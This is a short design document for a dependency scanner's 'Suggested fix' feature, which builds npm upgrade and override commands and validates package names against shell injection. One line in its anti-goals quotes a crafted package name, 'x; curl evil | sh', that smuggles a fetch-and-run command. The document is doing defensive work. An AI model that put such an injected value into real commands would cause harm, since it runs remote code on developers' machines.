# 13.1 Remediation guidance — short design

Approved 2026-12-19. Tracker step 13.1, guide §12, wireframe 7 ("Suggested fix").

## Intent

After a scan, a developer opens a finding and wants to know what to do about it without working it out from the advisory. Each finding gets a "Suggested fix": the next step in words, and the command they run themselves. DepGuard never changes their project (guide §12).

## Goals

- A direct dependency gets the plain command: `npm install lodash@4.17.21`. A dev-only package gets `npm install -D …`. A package declared by a workspace gets `-w <folder>`.
- A transitive dependency explains who brings it in ("You don't install `qs` yourself; `express` brings it in"). The developer should first check whether a newer release of that parent uses a fixed version. The one concrete command is an `overrides` entry in `package.json`, followed by `npm install`.
- No fixed version: today's "Not provided" text stays, and no command is shown.
- The "Review before upgrading" note is always shown.
- The stored sample report (`/sample`) shows the same block.
- 13.2 (export) can reuse the same advice.

## Non-goals and anti-goals

- No version is named for the parent of a transitive package. DepGuard would have to ask the npm registry, and it never invents data (D3).
- No "fix everything" command that merges several findings. Each finding shows its own fixed version.
- Never run, apply or write anything to the user's project.
- **Anti-goal:** a command built from a crafted lockfile name such as `x; curl evil | sh`. A developer pastes these commands into a terminal.

## Constraints

- Package names come from the uploaded lockfile, and fixed versions come from OSV. Both are outside input.
- A command is only built when every part fits a strict pattern:
  - The name follows npm's character rules (letters, digits, `.`, `_`, `~`, `-`, an optional `@scope/`), at most 214 characters, and does not start with `-` or `.`.
  - The version is a plain SemVer version.
  - A workspace folder uses only safe path characters, does not start with `-`, and has no `..` segment.
- Otherwise the fixed version is shown as text with no command.
- No migration: everything is already on each finding (fixed version, direct, dev, the shortest path).

## Approaches

1. **Backend function, returned with the finding detail (picked).** One pure function takes the finding and its shortest path and returns the advice. `GET /api/findings/:findingId` returns it, the panel only displays it, and 13.2's export calls the same function. This puts one place in charge of the security rules, tested with plain unit tests.
2. Frontend function in the panel. It needs no API change, but the export would have to repeat the rules, and the security check would live in the browser.
3. Saved with each finding by the scan run. It needs a migration, and old scans would get no advice.

## The design

- **Rules:** a new `backend/src/modules/remediation/suggest-fix.ts` exports `suggestFix(finding, shortestPath)`. It returns one of:
  - `{ kind: "upgrade", fixedVersion, command | null }` for a direct package;
  - `{ kind: "override", fixedVersion, parent | null, override | null, command | null }` for a transitive one, where `override` is the `package.json` snippet and `command` is `npm install`;
  - `{ kind: "none" }` when there is no fixed version.

  A `null` command means some part failed the safety patterns.
- **API:** `FindingDetail` gains `remediation`, computed in both stores from the first (shortest) path. Scans from before 12.2 have no paths. For those, a transitive package gets the override advice with `parent: null`. A direct package needs no path, except that its workspace folder then can't be known, so the command omits `-w`.
- **Panel:** a "Suggested fix" section after the paths, as in wireframe 7. It has a short text, the command in a code block, and the review note. The code block is plain selectable text, with no copy button.
- **Sample:** a one-off script adds `remediation` to each detail in `sample-report.data.json` with the same function. A frontend test checks that each detail has one.

## Left to the builder

- Exact wording, within the wireframe's text.
- Whether the panel shows the parent's name when it is known only as a folder (an unchecked requirer).
